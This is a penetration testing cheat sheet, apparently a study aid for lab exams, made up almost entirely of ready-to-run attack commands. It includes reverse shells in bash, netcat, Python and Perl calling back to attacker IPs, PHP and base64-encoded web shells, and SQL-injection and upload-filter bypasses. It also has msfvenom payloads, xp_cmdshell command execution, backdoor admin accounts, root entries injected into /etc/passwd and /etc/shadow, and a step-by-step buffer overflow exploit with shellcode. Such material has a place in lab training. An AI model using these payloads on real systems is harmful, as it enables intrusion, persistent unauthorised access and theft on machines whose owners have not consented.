# Welcome to the Penetration Testing CheatSheet

***

## GENERAL
***




### * Nmap Scanning

***

##### Fast results with version

`nmap -sV --min-rate 5000 target -p-`

##### Fast results with version and run default vuln scripts

`nmap -sV -sC --max-retries 1 --min-rate 5000 target -p-`

##### Check for vulnerable services with Nmap related scripts

`nmap --script vuln target -p445`

##### Port knocking with Nmap    

`for x in 7000 8000 9000; do nmap -Pn --host_timeout 201 --max-retries 0 -p $x 10.10.10.10; done`    

### * Directory Traversal

***

##### GoBuster Basic
 
`gobuster -u http://target -w /usr/share/wordlists/dirb/big.txt -t 200`

##### GoBuster No Certificate Check, SSL 

`gobuster -u https://target -w /usr/share/wordlists/dirb/big.txt -t 200 -k`

##### WFUZZ Basic

`wfuzz -c -z file,/usr/share/wordlists/wfuzz/general/big.txt --hc 404,403 -u http://target/FUZZ`

##### ffuf Basic 

`ffuf -w /usr/share/wordlists/dirb/big.txt -u https://target/FUZZ`

##### ffuf Get Fuzzing

`ffuf -w /path/to/paramnames.txt -u https://target/script.php?FUZZ=test_value -fs 4242`

##### ffuf Password POST request Fuzzing , ignore results that are 401 error code

`ffuf -w /usr/share/wordlists/rockyou.txt -X POST -d "username=admin\&password=FUZZ" https://target/login.php -fc 401`

### * Web Tools

***

##### Wordpress scanner     
`wpscan -url http://target/ -enumerate p`    

##### Joomla scanner     
`joomscan -u http://target/`    

##### Nikto Basic

`nikto -h http://target`

##### Cadaver Basic ( WebDav Client ) 

`cadaver target`

##### Cadaver Basic upload ( WebDav Client ) 

1. `cadaver target `

2. `put local_path_to_file eg . put /root/Desktop/shell.asp`

3. `if .asp is not allowed to be uploaded, try .txt and then type cp shell.txt shell.asp OR cp shell.txt shell.asp;.txt`

##### Kadimus ( when using php://input ) 

`./kadimus -u https://target/section.php?page=php://input%00 -C \ '<?php echo shell_exec("bash -i >& /dev/tcp/1.1.1.1/4444 0>&1 2>&1"); ?>' -T input`

##### Curl ( when using php://input )

`curl -s --data "<? echo shell_exec('bash -i >& /dev/tcp/10.1.1.1/443 0>&1');?>" "http://target/admin.php?path=php://input%00"`
    
##### Web SQL Bypasses        
`' or 1=1 LIMIT 1 --`    
`' or 1=1 LIMIT 1 -- -`    
`' or 1=1 LIMIT 1#`    
`'or 1#`    
`' or 1=1 --`    
`' or 1=1 -- -`    

##### OS Command Injection    
`cmd1|cmd2  : Uses of | will make command 2 to be executed weather command 1 execution is successful or not.`    
`cmd1;cmd2  : Uses of ; will make command 2 to be executed weather command 1 execution is successful or not.`    
`cmd1||cmd2  : Command 2 will only be executed if command 1 execution fails.`    
`cmd1&&cmd2 : Command 2 will only be executed if command 1 execution succeeds.`    
`$(cmd) : For example, echo $(whoami) or $(touch test.sh; echo 'ls' > test.sh)`    
`'cmd' : It's used to execute specific command. For example, 'whoami'`    
`>(cmd): <(ls)`    
`<(cmd): >(ls)`    

### * LFI Example    
***

`http://target/index.php?id=../../../../../etc/passwd%00`    

### * Receive traffic coming to you         
***
`tcpdump -i interface`    

### * File Upload Bypasses    
***
`Content-Type —>Change the parameter in the request header using Burp, ZAP etc.`    
`Put server executable extensions like file.php5, file.shtml, file.asa, file.cert`    
`Changing letters to capital form file.aSp or file.PHp3`    
`Using trailing spaces and/or dots at the end of the filename like file.asp… … . . .. .. , file.asp , file.asp.`    
`Use of semicolon after the forbidden extension and before the permitted extension example: file.asp;.jpg (Only in IIS 6 or prior)`    
`Upload a file with 2 extensions—> file.php.jpg`    
`Use of null character—> file.asp%00.jpg`    
`Create a file with a forbidden extension —> file.asp:.jpg or file.asp::$data`    

### * NFS       

***
`showmount -e 1.1.1.1`        
`mkdir /tmp/test`    
`mount -t nfs 1.1.1.1:/<results in showmount -e> /tmp/test`    

### * SMBCLIENT ( use when connecting to smb share )    

***
`smbclient -U user //1.1.1.1/share`    
`try no password`    

### * File Transfers    

***
##### Running a Python Web HTTP Server    

`python -m SimpleHTTPServer 80`

##### In Windows Environment

###### In reverse shell
`echo strUrl = WScript.Arguments.Item(0) > wget.vbs`    
`echo StrFile = WScript.Arguments.Item(1) >> wget.vbs`    
`echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs`    
`echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs`    
`echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs`    
`echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs`    
`echo Dim http,varByteArray,strData,strBuffer,lngCounter,fs,ts >> wget.vbs`    
`echo Err.Clear >> wget.vbs`    
`echo Set http = Nothing >> wget.vbs`    
`echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs`    
`echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs`    
`echo If http Is Nothing Then Set http = CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs`    
`echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs`    
`echo http.Open "GET",strURL,False >> wget.vbs`    
`echo http.Send >> wget.vbs`    
`echo varByteArray = http.ResponseBody >> wget.vbs`    
`echo Set http = Nothing >> wget.vbs`    
`echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs`    
`echo Set ts = fs.CreateTextFile(StrFile,True) >> wget.vbs`    
`echo strData = "" >> wget.vbs`    
`echo strBuffer = "" >> wget.vbs`    
`echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs`    
`echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1,1))) >> wget.vbs`    
`echo Next >> wget.vbs`    
`echo ts.Close >> wget.vbs`    

###### Execute
`cscript wget.vbs http://10.1.1.1/file.exe file.exe`

OR 

###### Download a the FTP server 
`pip install pyftpdlib`

###### Running a FTP server
`python -m pyftpdlib -p 21 -w`

###### In reverse shell

`echo open 10.10.10.10 > ftp.txt`    
`echo USER anonymous >> ftp.txt`    
`echo ftp >> ftp.txt`    
`echo bin >> ftp.txt`    
`echo GET file >> ftp.txt`    
`echo bye >> ftp.txt`    

###### Execute

`ftp -v -n -s:ftp.txt`

OR 

###### Powershell Download     
`powershell -c "(new-object System.Net.WebClient).DownloadFile('http://10.10.10.10/PsExec.exe','C:\Users\hostname\Desktop\PsExec.exe')"`

OR

###### Powershell Download     
`IEX (new-object System.Net.WebClient).DownloadFile('http://10.10.10.10/PsExec.exe','C:\Users\hostname\Desktop\PsExec.exe')"`    

OR    

###### Certutil Download    
`certutil.exe -urlcache -split -f https://myserver/filename outputfilename`

##### In Linux Environment

`wget http://target/file.exe`

nano/vi the file and copy paste in.

### * Interactive Shell
***

**_Enter while in reverse shell_**

`python -c 'import pty; pty.spawn("/bin/bash")'`    
`Ctrl-Z`    

**_In Kali_**

`stty raw -echo`    
`fg`    

**_In reverse shell_**

`reset`    
`export SHELL=bash`    
`export TERM=xterm-256color`    
`stty rows <num> columns <cols>`    

#### * Reverse Shells
***

**Bash shell**

`bash -i >& /dev/tcp/10.10.10.10/4443 0>&1`

**Netcat without -e flag**

`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.10.10 4443 >/tmp/f`

**Netcat Linux**

`nc -e /bin/sh 10.10.10.10 4443`

**Netcat Windows**

`nc -e cmd.exe 10.10.10.10 4443`

**Python**

`python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.10.10",4443));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'`

**Perl**

`perl -e 'use Socket;$i="10.10.10.10";$p=4443;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`

**PHP  Perl Base64 Encoded Web Shell**

`<?php $i=base64_decode("cGVybCAtZSAndXNlIFNvY2tldDskaT0iMTAuMTEuMC4xNjkiOyRwPTQ0Mztzb2NrZXQoUyxQRl9JTkVULFNPQ0tfU1RSRUFNLGdldHByb3RvYnluYW1lKCJ0Y3AiKSk7aWYoY29ubmVjdChTLHNvY2thZGRyX2luKCRwLGluZXRfYXRvbigkaSkpKSl7b3BlbihTVERJTiwiPiZTIik7b3BlbihTVERPVVQsIj4mUyIpO29wZW4oU1RERVJSLCI+JlMiKTtleGVjKCIvYmluL3NoIC1pIik7fTsn==");echo system($i);?>`

### * MSFVenom
***

##### Java

`msfvenom -p java/shell_reverse_tcp LHOST=10.1.1.1 LPORT=4444 -f war > test.war`

##### Windows

`msfvenom -p windows/shell_reverse_tcp LHOST=10.10.10.10 LPORT=4443 -f asp -e x86/shikata_ga_nai -o shell.asp`

##### Linux x86

`msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.10.10.10 LPORT=443 EXITFUNC=process -f js_le`

`msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.11.0.169 LPORT=443 CMD=/bin/sh PrependChrootBreak=true --smallest -f python -v payload -b '\x09\x0a\x0b\x0c\x0d\x20\xff'`    

### * Mail Servers
***

**Connecting to IMAPSSL server**

`openssl s_client -connect target:993 -crlf`    
`LOGIN username password`    
`LIST "" *`    
`SELECT INBOX`    
`STATUS INBOX (MESSAGES)`    
`FETCH 1 ALL`    
 
**Connecting to POP3 server**

`telnet target 110`        
`USER username`    
`PASS password`    
`LIST`    
`RETR number`    

### * MS-SQL
***

**use mssqlclient.py located at /usr/share/doc/python-impacket/examples/mssqlclient.py**

`python mssqlclient.py thinc.local/username:password@target -port port`       
default usernames are sa , root    
`SELECT name FROM master..sysdatabases`    
`go`     
if you see a list of databases, you are system administrator!       

**Configuring Shell**    
`exec sp_configure ‘show advanced options’, 1`    
`go`    
`reconfigure`    
`go`    
`exec sp_configure ‘xp_cmdshell’, 1`    
`go`    
`reconfigure`    
`go`    
`xp_cmdshell 'dir C:\'`    
`go`    

**Enable RDP**     
`xp_cmdshell 'reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f'`    

**Uploading nc.exe to windows environment in mssql shell**    

`xp_cmdshell echo open 10.11.0.169 > ftp.txt`    
`xp_cmdshell echo USER anonymous >> ftp.txt`    
`xp_cmdshell echo ftp >> ftp.txt`    
`xp_cmdshell echo bin >> ftp.txt`    
`xp_cmdshell echo GET nc.exe >> ftp.txt`    
`xp_cmdshell echo bye >> ftp.txt`    

**Execute**    

`xp_cmdshell ftp -v -n -s:ftp.txt`     

### * Password Cracking 
***
`john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`

### * Escaping rbash shell    
***
`BASH_CMDS[a]=/bin/sh;a`     
`/bin/bash`    
`export PATH=$PATH:/bin/`    
`export PATH=$PATH:/usr/bin`    

### * SHELL, PATH IS MISSING    
`export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`    
`export TERM=xterm`     
`export SHELL=bash`    

## Port forwarding 
***
`nano /etc/proxychains.conf`    
`ssh -f -N -D 9050 username@10.1.1.1`    
`proxychains command eg. proxychains firefox`    

## Privilege Escalation
***

##### In Windows Environment
`systeminfo`

**Finding unquoted paths**    
`wmic service get name,displayname,pathname,startmode |findstr /i "Auto" |findstr /i /v "C:\Windows\\" |findstr /i /v """`       


**Finding permissions for files**    
Look out for ( F ), ( C ), ( M )    

For XP and older    
`cacls "C:\folder\file.exe"`    

Process    
`sc query state= all | findstr "SERVICE_NAME:" >> Servicenames.txt`    

`FOR /F %i in (Servicenames.txt) DO echo %i`     
`type Servicenames.txt`    

`FOR /F "tokens=2 delims= " %i in (Servicenames.txt) DO @echo %i >> services.txt`    

`FOR /F %i in (services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> path.txt`    

For Vista and above    
`icacls "C:\folder\file.exe"`    

Process    
`for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> c:\windows\temp\permissions.txt`    
`for /f eol^=^"^ delims^=^" %a in (c:\windows\temp\permissions.txt) do cmd.exe /c icacls "%a"`    

**Adding user and adding user to administrator and remore desktop group in file**    
`echo net user backdoor backdoor /add >> test.cmd`    
`echo net localgroup administrators backdoor /add >> test.cmd`    
`echo net localgroup "Remote Desktop users" backdoor /add >> test.cmd`    

**RDP with shared folder from your kali**    
`rdesktop 10.2.2.86 -u test -p test123 -r disk:tmp=/root/Desktop/OSCP`    

**Files that we can change bin path**    
`accesschk.exe /accepteula -uwcqv username * > report.txt`    
`more report.txt`    

**Check Permission for one of the services**    
`accesschk-xp.exe /accepteula -ucqv <service_name>`

**Check service configuration**    
`sc qc <service_name>`    

**Change the configuration for this service**    
`sc config <service_name> binpath= "c:\inetpub\nc.exe -nv 10.11.0.105 5555 -e cmd.exe"`    
`sc config <service_name> obj= ".\LocalSystem" password= "" sc config <service_name> start= "demand"`    

**Stop and Start Service**    
`sc stop <service_name>`    
`sc start <service_name>`     

##### In Linux Environment    

**Check Kernel and OS vulnerabilities**    
`uname -a`    
`cat /etc/issue`          
`cat /etc/*-release`        

**Check Sudo Privileges**    
`sudo -V`    
`sudo -l`    
`sudo su -` if ALL is observed. change to root without any password    
If not look out for what files!    
eg. sudo -u victim /usr/bin/awk 'BEGIN {system("/bin/bash")}'    

https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/  

**Check For Lazy Administration**    
Show who have an account in the machine , normal user accounts normally :1000: and above for unix   
`cat /etc/passwd`    
Try different default passswords such as the username itself , password , root , letmein example    
`su tom`    
`tom`     

**Check Cronjob ( any weird scripts running? )**    
`crontab -l`    

**Permissions for files**    
`ls -lah /etc/passwd`    
`ls -lah /etc/shadow`    

if user can write into these files , just add root user and password by:   
`echo root1::0:0:root:/root:/bin/bash >> /etc/passwd`    

`ls -lah /etc/shadow`    
create password:        
`openssl passwd -1 -salt xyz  yourpass`    
`echo 'root:$1$xyz$X5pC0RUqKE5mOgXcDDgFk0:17774:0:99999:7:::' > shadow`    

`ls -lah /etc/sudoers`    

if user can write into this file, just add user to sudoer list    
`username ALL=(ALL) ALL`    
`echo "currentusername ALL=NOPASSWD:ALL" >> /etc/sudoers`    



**Home Directory**
Go to users home directory and read in their Desktop/Documents if theres any interesting files    
`cd /home/username ; ls -lah`    
`cat .bash_history; cat .nano_history;`    

**Always write files in /dev/shm because its save on memory and not disk**    
`cd /dev/shm`    

**Check what services are running as root**    
`ps aux | grep root`    
Look for vulnerable/privileged components such as: mysql, sudo, udev, python    

**If Mysql is running as root, you can run commands using sys_exec(). For instance, to add user to sudoers**    
`sys_exec('usermod -a -G admin username')`    



**Check for config files**    
`cat /etc/syslog.conf`    
`cat /etc/chttp.conf`     
`cat /etc/lighttpd.conf`    
`cat /etc/cups/cupsd.conf`    
`cat /etc/inetd.conf`    
`cat /etc/apache2/apache2.conf`    
`cat /etc/my.conf`    
`cat /etc/httpd/conf/httpd.conf`     
`cat /opt/lampp/etc/httpd.conf`     
`find /etc/ -writable -type f 2>/dev/null`        
`ls -aRl /etc/ | awk '$1 ~ /^.*r.*/`    
`Check for config.php files in webservices files as well`    

**Finding passwords in a file**     
`grep -i pass [filename]`     

**Finding SUID files**    
`find / -perm -u=s -type f 2>/dev/null`   
`https://pentestlab.blog/2017/09/25/suid-executables/`    

**Finding interesting file system**    
`cat /etc/fstab`    

**Adding user to passwd.dav file, which maybe you can mount later**
`htpasswd -c passwd.dav test`

### * Buffer Overflow

***

1. Use fuzzer.py to check where does the buffer overflow occurs. ( limit of the buffer. second last number that is printed ) 
2. Replicate the crash, delete the filling of buffer code and add this line    
`buffer='A' * number`    
Run the replicatingcrash.py script to test if we can reproduce the crash
3. Use pattern_create.rb to create a unique string so that we can identify where is the EIP in memory    
`/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l number`     
4. Replace buffer with the unique string. Run it and notice in immunity debugger the EIP number. for example, 39694438 
5. find where is the offset ( the part where is actually overrrides the buffer, a offset number will be returned )    
`/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q 39694438`    
6. Change your buffer to (remember to keep the integrity of buffer size from the start )    
`buffer='A'*offset_number + 'B'*4 + 'C'* number-offset_number-4`    
7. Check if buffer is overwritten with 4 Bs
8. typically reverse shell requires 350-400 space , so just add about 800 to buffer.
`buffer='A'*offset_number + 'B'*4 + 'C'* number-offset_number-4 + 800` 
9. identify badcharacters next. use badchars.py , add all the different hex value to take over the Cs in the buffer    
`badchars = (    
"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10"
"\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20"
"\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30"
"\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40" 
"\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50"
"\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60"
"\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70"
"\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80"
"\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90"
"\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0"
"\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0"
"\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0"
"\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0"
"\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0"
"\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0"
"\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff" )    
buffer='A' * 2606 + 'B' * 4 + badchars`    
10. run script. and look out for the missing values, repeat step until you remove all bad characters ( right click at esp in the top right and click follow in dump )
11. Next, ESP always changing so hardcoding wont work. So we need to find JMP ESP command and put it in the EIP , so we always will go to ESP and run our shellcode from there. To find JMP ESP command, we can type `!mona modules` at the bottom of immunity debugger. and look for false false false false true. basically no aslr , rebase , and dep. Click e ontop and find the .dll , double click it OR click t to see it in the main view. 
12. Right click and search for `jmp esp` command or search for sequence `push esp retn` , if nothing is found. we need to look in the whole dll. this can be done by using `/usr/share/metasploit-framework/tools/exploit/nasm_shell.rb` to look for what is the opcode for jmp esp, ( which is FFE4 , \xff\xe4 ) and use mona module to find by `!mona find -s "\xff\xe4" -m slmfc.dll`
13. after seeing the results , find that there is no bad characters in the memory address , click the button with one black right arrow and 4 black boxes to go to the express , paste the memory address without 0x. so just 5f4a358f
14. so now knowing the address of JMP ESP command. change your python script `'B' * 4 to the address ( remember its reverse because x86 architecture stores address in little endian format ) so its `\x8f\x35\x4a\x5f`
15. next re attach your slmail. go the the address where jmp esp again , set a breakpoint there by pressing `F2` , run your jmpesp.py script. then press f7 to execute the step. if you see things like INC ebx , means your shellcode will be executed. Now you can control the flow.     
16. Next is generating the shellcode    
` msfvenom -p windows/shell_reverse_tcp LHOST=10.1.1.1 LPORT=443 -f c -a x86 --platform windows -b "\x00\x0a\x0d" -e x86/shikata_ga_nai`    
17. notice the payload size , and minus it off the buffer from the C part, put it in front of C. Also add 16 NOPs ( \x90 ) before the shellcode so the line would look something like this.     
`buffer='A' * 2606 + '\x8f\x35\x4a\x5f' + "\x90" * 16 + shellcode + 'C' * (3500-2606-4-351-16)`    
18.

**STAGED PAYLOAD**
If extending the buffer doesnt work , we need a staged payload
1. identify which register brings you to your buffer. just right click and follow in dump and see if your buffer is there
2. notice if there is anything infront of your buffer AAA.....
3. If there is we need to add opcode for example
`add eax, 12`    
`jmp eax`    
So essentially what we are doing is adding to the payload to override the things in front launch jmp eax where your shellcode is stored.    
change buffer to `crash = "\x41" * 4368 + "B" * 4 + "\x83\xc0\x0c\xff\xe0\x90\x90"`     